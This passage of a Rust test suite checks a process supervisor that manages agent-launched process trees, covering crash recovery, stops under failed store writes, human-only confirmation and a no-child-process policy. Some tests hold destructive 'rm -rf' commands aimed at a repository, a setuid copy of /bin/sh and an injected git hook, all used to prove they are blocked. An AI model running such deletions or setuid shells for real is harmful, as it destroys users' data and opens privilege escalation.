    fx.register(MachineResource {
        name: "gpu".into(),
        capacity: 2,
        physical: true,
        labels: vec![],
    });
    let a = fx.agent("agent-a", "project-a", "s-a");
    let running = lease(fx.acquire(&a, "gpu", json!({})));
    let lost = lease(fx.acquire(&fx.agent("agent-c", "project-a", "s-c"), "gpu", json!({})));
    // A crash: the earlier boot launched a tree and recorded it, then died without stopping it.
    let tree = NativeProcessHost.spawn(&sleeping_tree(30)).unwrap();
    let identity = tree.identity().clone();
    std::mem::forget(tree);
    let platform = NativeProcessHost.platform().to_owned();
    let (lr, ll) = (running.id.clone(), lost.id.clone());
    let ident = identity.clone();
    fx.write(move |tx| {
        let mut p = tx.resources().insert_process(NewProcess {
            id: Id::new("process-running").unwrap(),
            platform: platform.clone(),
            scope_verification_required: false,
            scope_worktree_id: None,
            program: "sh".into(),
            argv_sha256: "a".repeat(64),
            operation_id: None,
            lease_id: Some(lr),
            actor: actor("agent-a"),
            session_id: None,
            project_id: Some(project("project-a")),
            root_id: Some(root("root-a")),
            assignment_id: None,
        })?;
        p.phase = ProcessPhase::Running;
        p.pid = Some(i64::from(ident.pid));
        p.birth = Some(ident.birth.clone());
        p.group = ident.group;
        p.revision = 2;
        tx.resources().update_process(&p, 1)?;
        // A launch whose identity was never recorded.
        tx.resources().insert_process(NewProcess {
            id: Id::new("process-lost").unwrap(),
            platform,
            scope_verification_required: false,
            scope_worktree_id: None,
            program: "sh".into(),
            argv_sha256: "b".repeat(64),
            operation_id: None,
            lease_id: Some(ll),
            actor: actor("agent-c"),
            session_id: None,
            project_id: Some(project("project-a")),
            root_id: Some(root("root-a")),
            assignment_id: None,
        })?;
        Ok(())
    });
    let fx = fx.restart();
    let sup = fx.supervisor();
    let report = sup.recover().unwrap();
    assert_eq!((report.killed, report.lost), (1, 1), "{report:?}");
    assert_eq!(
        NativeProcessHost.probe(&identity),
        Probe::Gone,
        "the orphaned tree was killed"
    );
    let read = |p: &str| {
        let p = id(p);
        fx.read(move |r| r.resources().process(&p)).unwrap()
    };
    assert_eq!(read("process-running").phase, ProcessPhase::Reaped);
    assert_eq!(read("process-lost").phase, ProcessPhase::Lost);
    // The lease served by the killed tree transferred; the lost one stays uncertain.
    assert_eq!(
        fx.stored(&running).end_reason,
        Some(LeaseEndReason::Reconciled)
    );
    assert_eq!(fx.stored(&lost).phase, LeasePhase::Uncertain);
    // Only a person can declare the lost launch stopped.
    let agent = fx.agent("agent-a", "project-a", "s-a");
    assert!(matches!(
        sup.confirm_stopped(&agent, &id("process-lost")),
        Err(ConfirmRefusal::HumanOnly)
    ));
    let user = fx.ctx("user-a", PrincipalKind::Human, None);
    let confirmed = match sup.confirm_stopped(&user, &id("process-lost")) {
        Ok(c) => c,
        Err(e) => panic!("{e:?}"),
    };
    assert_eq!(confirmed.phase, ProcessPhase::Reaped);
    assert_eq!(
        fx.stored(&lost).end_reason,
        Some(LeaseEndReason::Reconciled)
    );
    let statement = fx.events("ProcessConfirmedStopped");
    assert_eq!(statement[0].actor, actor("user-a"));
    // A second recovery finds nothing left to reconcile.
    let again = sup.recover().unwrap();
    assert_eq!(
        (again.killed, again.lost, again.reaped, again.uncertain),
        (0, 0, 0, 0)
    );
}

// ---------------------------------------------------------------------------------------------
// Native stops never depend on a successful store write

/// The store, except that every write is refused while `refuse` is set (a full disk).
struct Refusing {
    inner: Arc<SqliteStore>,
    refuse: Arc<std::sync::atomic::AtomicBool>,
}
impl ApplicationStore for Refusing {
    fn info(&self) -> StoreInfo {
        self.inner.info()
    }
    fn submit_write(
        &self,
        options: WriteOptions,
        job: Box<dyn WriteJob>,
    ) -> Result<(), StorageError> {
        if self.refuse.load(Ordering::SeqCst) {
            return Err(StorageError::unavailable(
                Unavailable::DiskFull,
                "disk full",
            ));
        }
        self.inner.submit_write(options, job)
    }
    fn read(
        &self,
        options: &ReadOptions,
        work: &mut dyn FnMut(&dyn ReadSnapshot) -> Result<(), StorageError>,
    ) -> Result<(), StorageError> {
        self.inner.read(options, work)
    }
}

#[test]
fn a_refused_record_write_never_skips_the_native_stop() {
    let _serial = serial();
    let fx = Fx::new();
    let refuse = Arc::new(std::sync::atomic::AtomicBool::new(false));
    let store: Arc<dyn ApplicationStore> = Arc::new(Refusing {
        inner: fx.store.clone(),
        refuse: refuse.clone(),
    });
    let sup = ProcessSupervisor::new(store, Arc::new(NativeProcessHost), fx.svc.clone());
    let (fs, roots) = policy_parts();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    let launch = || {
        sup.launch(
            &a,
            LaunchRequest {
                spec: sleeping_tree(30),
                operation_id: None,
                lease: None,
                approved_hold: false,
            },
            &policy,
        )
        .unwrap()
    };
    let (first, second) = (launch(), launch());
    refuse.store(true, Ordering::SeqCst);
    // The `Stopping` write fails: the tree is still stopped, and the failure is reported with
    // what the native stop verified.
    match sup.cancel(&first, Duration::from_millis(500), Duration::from_secs(10)) {
        Err(StopFailure {
            outcome: StopOutcome::Reaped { .. },
            error: StorageError::StorageUnavailable { .. },
        }) => {}
        other => panic!("{other:?}"),
    }
    assert_eq!(NativeProcessHost.probe(&first.identity), Probe::Gone);
    // Shutdown stops every tree although each record write fails, and reports each.
    let report = sup.shutdown(Duration::from_millis(500), Duration::from_secs(10));
    assert_eq!(report.stopped.len(), 2, "the unrecorded tree stays owned");
    assert!(
        report.stopped.iter().all(|(_, r)| matches!(
            r,
            Err(StopFailure {
                outcome: StopOutcome::Reaped { .. },
                ..
            })
        )),
        "{:?}",
        report.stopped
    );
    assert!(report.reconciliation.is_err());
    assert_eq!(NativeProcessHost.probe(&second.identity), Probe::Gone);
    // The records were left where they can still be reconciled: once writes succeed, the
    // retained trees are recorded `Reaped`.
    let read = |p: &OwnedProcess| {
        let id = p.id.clone();
        fx.read(move |r| r.resources().process(&id)).unwrap().phase
    };
    assert_eq!(read(&first), ProcessPhase::Running);
    assert_eq!(read(&second), ProcessPhase::Running);
    refuse.store(false, Ordering::SeqCst);
    let report = sup.shutdown(Duration::from_millis(100), Duration::from_secs(5));
    assert_eq!(report.into_result().unwrap().len(), 2);
    assert_eq!(
        (read(&first), read(&second)),
        (ProcessPhase::Reaped, ProcessPhase::Reaped)
    );
    // The retried settlement still records that the stop ended each tree.
    let detail = |p: &OwnedProcess| {
        let id = p.id.clone();
        fx.read(move |r| r.resources().process(&id)).unwrap().detail
    };
    assert_eq!(detail(&first).as_deref(), Some(STOPPED_ON_REQUEST));
    assert_eq!(detail(&second).as_deref(), Some(STOPPED_ON_REQUEST));
    assert!(sup.owned().is_empty());
    // So does a retry by polling.
    let third = launch();
    refuse.store(true, Ordering::SeqCst);
    assert!(
        sup.cancel(&third, Duration::from_millis(500), Duration::from_secs(10))
            .is_err()
    );
    refuse.store(false, Ordering::SeqCst);
    assert!(matches!(
        sup.poll(&third),
        Ok(Some(StopOutcome::Reaped { .. }))
    ));
    assert_eq!(read(&third), ProcessPhase::Reaped);
    assert_eq!(detail(&third).as_deref(), Some(STOPPED_ON_REQUEST));
}

// ---------------------------------------------------------------------------------------------
// Preflight in the child's environment

#[cfg(unix)]
#[test]
fn launch_preflight_resolves_targets_in_the_childs_environment() {
    let _serial = serial();
    let fx = Fx::new();
    let sup = fx.supervisor();
    // A registered primary repository under a directory that is the child's home, not ours.
    let scratch = Scratch::new("child-home");
    let projects = scratch.path("projects");
    let repo = format!("{projects}/repo");
    std::fs::create_dir_all(format!("{repo}/.git")).unwrap();
    fx.h.sql_with(
        "INSERT INTO repositories(id,canonical_location,revision) VALUES('repo-a',?1,1)",
        &repo,
    );
    let fs = NativeFilesystem::default();
    let roots = ProtectedRoots::read(&*fx.store, Vec::new(), None).unwrap();
    let policy = LaunchPolicy {
        fs: &fs,
        roots: &roots,
        protected_branches: &[],
    };
    let a = fx.agent("agent-a", "project-a", "s-a");
    // Each `$` reference is quoted: the temporary folder may have a space in its name (the macOS
    // CI runner's does), and an unquoted expansion of it splits into other targets.
    for (script, var) in [
        ("rm -rf ~/repo", "HOME"),
        ("rm -rf \"$HOME/repo\"", "HOME"),
        ("rm -rf \"$TARGET_ROOT\"/repo", "TARGET_ROOT"),
        ("rm -rf \"${TARGET_ROOT}\"/repo", "TARGET_ROOT"),
    ] {
        for approved in [false, true] {
            let mut spec = shell(script);
            spec.env = vec![(var.to_owned(), projects.clone())];
            let refusal = sup
                .launch(
                    &a,
                    LaunchRequest {
                        spec,
                        operation_id: None,
                        lease: None,
                        approved_hold: approved,
                    },
                    &policy,
                )
                .err();
            assert!(
                matches!(refusal, Some(LaunchRefusal::Blocked(_))),
                "{script} with {var} set (approved {approved}): {refusal:?}"
            );
        }
    }
    assert!(
        std::path::Path::new(&repo).join(".git").exists(),
        "the repository survived"
    );
    // Nothing was launched or recorded.
    let none = fx.read(|r| r.resources().processes(&ProcessFilter::Unsettled, None, 10));
    assert!(none.is_empty());
}

#[test]
fn one_shot_and_interactive_stdin_both_reach_the_owned_child() {
    let _serial = serial();
    for interactive in [false, true] {
        let mut spec =
            ProcessSpec::new(&["git".into(), "hash-object".into(), "--stdin".into()]).unwrap();
        spec.capture_output = true;
        spec.pipe_stdin = interactive;
        spec.stdin = (!interactive).then(|| b"hello\n".to_vec());
        let mut tree = NativeProcessHost.spawn(&spec).unwrap();
        if interactive {
            let mut input = tree
                .take_input()
                .expect("interactive stdin remains owned by the tree");
            std::io::Write::write_all(&mut input, b"hello\n").unwrap();
            drop(input);
        } else {
            assert!(
                tree.take_input().is_none(),
                "one-shot writer owns and closes stdin"
            );
        }
        let (mut stdout, _) = tree.take_output().unwrap();
        let (sent, received) = std::sync::mpsc::channel();
        std::thread::spawn(move || {
            let mut out = String::new();
            let result = std::io::Read::read_to_string(&mut stdout, &mut out).map(|_| out);
            let _ = sent.send(result);
        });
        let output = received.recv_timeout(Duration::from_secs(30));
        drop(tree); // Stop the owned child even when the read did not finish.
        assert_eq!(
            output.expect("stdin reached EOF").unwrap().trim(),
            "ce013625030ba8dba906f756967f9e9ca394464a"
        );
    }
}

#[test]
fn conflicting_stdin_modes_are_refused_before_spawn() {
    let _serial = serial();
    let mut spec = ProcessSpec::new(&["a-program-that-must-never-launch".into()]).unwrap();
    spec.pipe_stdin = true;
    spec.stdin = Some(Vec::new());
    assert!(matches!(NativeProcessHost.spawn(&spec),
        Err(devworks_core::ports::process::ProcessError::Spawn(message))
            if message.contains("mutually exclusive")));
}

#[cfg(any(target_os = "macos", target_os = "linux", windows))]
#[test]
fn current_host_identity_is_the_actual_process_and_wrong_birth_is_not_alive() {
    let _serial = serial();
    let host = NativeProcessHost;
    let identity = host.current_identity().expect("native self birth token");
    assert_eq!(identity.pid, std::process::id());
    assert!(!identity.birth.is_empty());
    assert_ne!(identity.birth, "unavailable");
    assert_eq!(identity.group, None);
    assert_eq!(host.probe(&identity), Probe::Alive);
    assert_eq!(host.current_identity(), Some(identity.clone()));
    let mut reused = identity.clone();
    reused.birth = different_birth(&identity.birth);
    assert_eq!(host.probe(&reused), Probe::Gone);
    let mut unavailable = identity.clone();
    unavailable.birth = "unavailable".into();
    assert!(matches!(host.probe(&unavailable), Probe::Unknown(_)));
    unavailable.birth.clear();
    assert!(matches!(host.probe(&unavailable), Probe::Unknown(_)));
    #[cfg(target_os = "linux")]
    {
        unavailable.birth = ":12345".into();
        assert!(matches!(host.probe(&unavailable), Probe::Unknown(_)));
    }
    assert_eq!(host.probe(&identity), Probe::Alive);
}

/// Change a numeric component while retaining the platform's actual captured token shape.
fn different_birth(birth: &str) -> String {
    let mut changed = birth.to_owned();
    let last = changed.pop().expect("native birth digit");
    changed.push(if last == '0' { '1' } else { '0' });
    changed
}

fn privileged_policy_test_context() -> bool {
    #[cfg(unix)]
    {
        // SAFETY: read-only credential queries.
        unsafe { libc::getuid() == 0 || libc::geteuid() == 0 }
    }
    #[cfg(not(unix))]
    {
        false
    }
}

fn policy_result(
    spec: &ProcessSpec,
) -> Result<(TreeStatus, String), devworks_core::ports::process::ProcessError> {
    let mut child = NativeProcessHost.spawn(spec)?;
    let deadline = Instant::now() + Duration::from_secs(15);
    let status = loop {
        let status = child.poll()?;
        if status.empty {
            break status;
        }
        assert!(
            Instant::now() < deadline,
            "native policy child did not finish"
        );
        std::thread::sleep(Duration::from_millis(5));
    };
    let mut error = String::new();
    if let Some((mut stdout, mut stderr)) = child.take_output() {
        let mut output = String::new();
        std::io::Read::read_to_string(&mut stdout, &mut output).unwrap();
        std::io::Read::read_to_string(&mut stderr, &mut error).unwrap();
    }
    Ok((status, error))
}

#[test]
fn required_no_child_processes_blocks_helpers_before_their_marker_and_keeps_the_parent_usable() {
    let _serial = serial();
    let scratch = Scratch::new("child-policy");
    let root = scratch.path("root-marker");
    let marker = scratch.path("child-marker");
    let finished = scratch.path("root-finished");
    let executable = std::env::current_exe().unwrap();
    let mut spec = if cfg!(windows) {
        ProcessSpec::new(&[
            executable.to_string_lossy().into_owned(),
            "--exact".into(),
            "no_child_policy_root_fixture".into(),
            "--ignored".into(),
            "--nocapture".into(),
            "--test-threads=1".into(),
        ])
        .unwrap()
    } else {
        shell(&format!(
            "printf root > '{root}'; '{}' --exact no_child_policy_marker_fixture --ignored --nocapture; printf finished",
            executable.display()
        ))
    };
    spec.env
        .push(("DEVWORKS_NO_CHILD_POLICY_MARKER".into(), marker.clone()));
    spec.env
        .push(("DEVWORKS_NO_CHILD_POLICY_ROOT".into(), root.clone()));
    spec.env
        .push(("DEVWORKS_NO_CHILD_POLICY_FINISHED".into(), finished.clone()));
    assert!(!spec.no_child_processes);
    spec.no_child_processes = true;
    spec.capture_output = true;
    let (status, error) = match policy_result(&spec) {
        Ok(result) => result,
        Err(devworks_core::ports::process::ProcessError::EnforcementUnavailable(_))
            if privileged_policy_test_context() =>
        {
            assert!(!std::path::Path::new(&root).exists());
            assert!(!std::path::Path::new(&marker).exists());
            return;
        }
        Err(error) => panic!("native no-child policy unavailable: {error}"),
    };
    assert!(
        std::path::Path::new(&root).exists(),
        "the constrained root ran: {status:?} {error}"
    );
    assert!(
        !std::path::Path::new(&marker).exists(),
        "an unreviewed child ran: {status:?} {error}"
    );
    if cfg!(windows) {
        assert!(
            std::path::Path::new(&finished).exists(),
            "the constrained native root remains usable: {status:?} {error}"
        );
    }
    spec.no_child_processes = false;
    let (control, error) = policy_result(&spec).unwrap();
    assert_eq!(control.exit_code, Some(0), "{error}");
    assert!(
        std::path::Path::new(&marker).exists(),
        "the unrestricted positive-control helper must actually run"
    );
}

#[test]
fn no_child_processes_keeps_native_git_add_commit_working_and_blocks_a_new_hook_alias() {
    let _serial = serial();
    let scratch = Scratch::new("child-policy");
    let repo = scratch.0.join("repo");
    let hooks = scratch.0.join("empty-hooks");
    std::fs::create_dir_all(&repo).unwrap();
    std::fs::create_dir_all(&hooks).unwrap();
    let executable = if cfg!(windows) {
        let output = std::process::Command::new("git")
            .arg("--exec-path")
            .output()
            .unwrap();
        assert!(output.status.success());
        let exec = PathBuf::from(String::from_utf8(output.stdout).unwrap().trim());
        exec.join("../../bin/git.exe")
            .canonicalize()
            .expect("the real Git for Windows executable, not its cmd shim")
    } else {
        std::env::split_paths(&std::env::var_os("PATH").unwrap())
            .map(|base| base.join("git"))
            .find(|path| path.is_file())
            .unwrap()
            .canonicalize()
            .unwrap()
    };
    let git = |args: &[&str], limited| {
        let mut argv = vec![executable.to_string_lossy().into_owned()];
        for (key, value) in [
            ("core.hooksPath", hooks.to_str().unwrap()),
            ("core.fsmonitor", ""),
            ("index.threads", "1"),
            ("pack.threads", "1"),
            ("checkout.workers", "1"),
            ("gc.auto", "0"),
            ("maintenance.auto", "false"),
            ("commit.gpgsign", "false"),
            ("tag.gpgsign", "false"),
        ] {
            argv.extend(["-c".into(), format!("{key}={value}")]);
        }
        argv.extend(args.iter().map(|v| v.to_string()));
        let mut spec = ProcessSpec::new(&argv).unwrap();
        spec.cwd = Some(repo.clone());
        spec.capture_output = true;
        spec.no_child_processes = limited;
        spec.clear_env = true;
        spec.env = std::env::vars()
            .filter(|(key, _)| !key.to_ascii_uppercase().starts_with("GIT_"))
            .collect();
        spec.env.extend(vec![
            ("GIT_CONFIG_NOSYSTEM".into(), "1".into()),
            ("GIT_CONFIG_GLOBAL".into(), scratch.path("no-global")),
            ("GIT_TERMINAL_PROMPT".into(), "0".into()),
        ]);
        policy_result(&spec)
    };
    assert_eq!(git(&["init", "-q"], false).unwrap().0.exit_code, Some(0));
    for args in [
        ["config", "user.name", "Native policy"],
        ["config", "user.email", "native@example.test"],
    ] {
        assert_eq!(git(&args, false).unwrap().0.exit_code, Some(0));
    }
    std::fs::write(repo.join("reviewed"), "first\n").unwrap();
    let staged = match git(&["add", "--", "reviewed"], true) {
        Ok(result) => result,
        Err(devworks_core::ports::process::ProcessError::EnforcementUnavailable(_))
            if privileged_policy_test_context() =>
        {
            return;
        }
        Err(error) => panic!("required native Git policy unavailable: {error}"),
    };
    assert_eq!(staged.0.exit_code, Some(0), "{}", staged.1);
    let committed = git(&["commit", "-m", "reviewed base"], true).unwrap();
    assert_eq!(committed.0.exit_code, Some(0), "{}", committed.1);
    // The capability-specific race supplements the unconditional native child-denial proof.
    // Older supported Git has no friendly hook aliases and keeps its existing version floor.
    let advertised = std::process::Command::new(&executable)
        .args(["help", "--config"])
        .output()
        .unwrap();
    if !String::from_utf8_lossy(&advertised.stdout).contains("hook.<friendly-name>.event") {
        return;
    }
    let marker = scratch.path("late-hook-marker");
    let command = format!(
        "printf unexpected > '{}'",
        marker.replace('\\', "/").replace('\'', "'\\''")
    );
    assert_ne!(
        git(
            &[
                "config",
                "--get-regexp",
                r"^hook\..*\.(event|command|enabled)$"
            ],
            false
        )
        .unwrap()
        .0
        .exit_code,
        Some(0)
    );
    assert_eq!(
        git(
            &["config", "hook.after-enumeration.event", "pre-commit"],
            false
        )
        .unwrap()
        .0
        .exit_code,
        Some(0)
    );
    assert_eq!(
        git(
            &["config", "hook.after-enumeration.command", &command],
            false
        )
        .unwrap()
        .0
        .exit_code,
        Some(0)
    );
    std::fs::write(repo.join("reviewed"), "second\n").unwrap();
    assert_eq!(
        git(&["add", "--", "reviewed"], true).unwrap().0.exit_code,
        Some(0)
    );
    let denied = git(&["commit", "-m", "late helper must not execute"], true).unwrap();
    assert_ne!(denied.0.exit_code, Some(0), "{}", denied.1);
    assert!(
        !std::path::Path::new(&marker).exists(),
        "new hook escaped process policy"
    );
    let control = git(&["commit", "-m", "positive helper control"], false).unwrap();
    assert_eq!(control.0.exit_code, Some(0), "{}", control.1);
    assert!(std::path::Path::new(&marker).exists());
}

/// A child process of `required_no_child_processes_blocks_helpers_before_their_marker_and_keeps_the_parent_usable`.
#[test]
#[ignore = "child process of the no-child-processes policy test, which runs it"]
fn no_child_policy_marker_fixture() {
    let marker = std::env::var_os("DEVWORKS_NO_CHILD_POLICY_MARKER")
        .expect("DEVWORKS_NO_CHILD_POLICY_MARKER is set by the policy test");
    std::fs::write(marker, "the external child actually executed").unwrap();
}

/// The Windows root process of the no-child-processes policy test.
#[cfg(windows)]
#[test]
#[ignore = "child process of the no-child-processes policy test, which runs it"]
fn no_child_policy_root_fixture() {
    let root = std::env::var_os("DEVWORKS_NO_CHILD_POLICY_ROOT")
        .expect("DEVWORKS_NO_CHILD_POLICY_ROOT is set by the policy test");
    std::fs::write(root, "the constrained native root actually executed").unwrap();
    let child = std::process::Command::new(std::env::current_exe().unwrap())
        .args([
            "--exact",
            "no_child_policy_marker_fixture",
            "--ignored",
            "--nocapture",
            "--test-threads=1",
        ])
        .status();
    if let Err(error) = child {
        eprintln!("native child launch was refused: {error}");
    }
    std::fs::write(
        std::env::var_os("DEVWORKS_NO_CHILD_POLICY_FINISHED").unwrap(),
        "the constrained root remains usable after attempting a child",
    )
    .unwrap();
}

#[cfg(unix)]
#[test]
fn required_child_policy_refuses_a_set_id_program_before_any_target_effect() {
    use std::os::unix::fs::PermissionsExt;
    let _serial = serial();
    let scratch = Scratch::new("child-policy-setid");
    let target = scratch.0.join("set-id-shell");
    std::fs::copy("/bin/sh", &target).unwrap();
    std::fs::set_permissions(&target, std::fs::Permissions::from_mode(0o4755)).unwrap();
    let marker = scratch.path("must-not-run");
    let mut spec = ProcessSpec::new(&[
        target.to_string_lossy().into_owned(),
        "-c".into(),
        format!("printf forbidden > '{marker}'"),
    ])
    .unwrap();
    spec.no_child_processes = true;
    assert!(matches!(
        NativeProcessHost.spawn(&spec),
        Err(devworks_core::ports::process::ProcessError::EnforcementUnavailable(_))
    ));
    assert!(!std::path::Path::new(&marker).exists());
}

#[test]
fn an_external_process_watch_only_reports_exit_from_its_verified_registration() {
    use devworks_core::ports::process::{ExternalProcessStatus as Status, NativeIdentity};
    use std::io::Write;
    use std::process::{Child, Command, Stdio};

    struct ChildGuard(Child);
    impl Drop for ChildGuard {
        fn drop(&mut self) {
            let _ = self.0.kill();
            let _ = self.0.wait();
        }
    }

    let _serial = serial();
    #[cfg(unix)]
    let mut command = {
        let mut command = Command::new("sh");
        command.args(["-c", "read gate; exit 7"]);
        command
    };
    #[cfg(windows)]
    let mut command = {
        let mut command = Command::new("cmd");
        command.args(["/d", "/c", "set /p wait= & exit /b 7"]);
        command
    };
    let mut child = ChildGuard(
        command
            .stdin(Stdio::piped())
            .stdout(Stdio::null())
            .stderr(Stdio::null())
            .spawn()
            .unwrap(),
    );
    let identity = NativeProcessHost::identity(child.0.id()).expect("native birth token");
    let host = NativeProcessHost;
    assert_eq!(host.inspect_external(&identity), Status::Running);
    let malformed = NativeIdentity {
        birth: "not-a-birth-token".into(),
        ..identity.clone()
    };
    assert!(matches!(
        host.watch_external(&malformed),
        Err(Status::InvalidIdentity)
    ));
    let mut wrong = identity.clone();
    let last = wrong.birth.pop().unwrap();
    wrong.birth.push(if last == '0' { '1' } else { '0' });
    assert_eq!(host.inspect_external(&wrong), Status::Different);
    assert!(matches!(
        host.watch_external(&wrong),
        Err(Status::Different)
    ));

    let mut registration = host.watch_external(&identity).expect("native registration");
    assert_eq!(registration.poll_exit().unwrap(), None);
    drop(host.watch_external(&identity).expect("second registration"));
    assert!(
        child.0.try_wait().unwrap().is_none(),
        "dropping a watch does not stop its process"
    );

    child.0.stdin.take().unwrap().write_all(b"go\n").unwrap();
    let deadline = Instant::now() + Duration::from_secs(10);
    let exit = loop {
        if let Some(exit) = registration.poll_exit().unwrap() {
            break exit;
        }
        assert!(Instant::now() < deadline, "no native exit notification");
        std::thread::sleep(Duration::from_millis(10));
    };
    assert_eq!(child.0.wait().unwrap().code(), Some(7));
    #[cfg(unix)]
    assert_eq!(exit.exit_code, None);
    #[cfg(windows)]
    assert_eq!(exit.exit_code, Some(7));
}
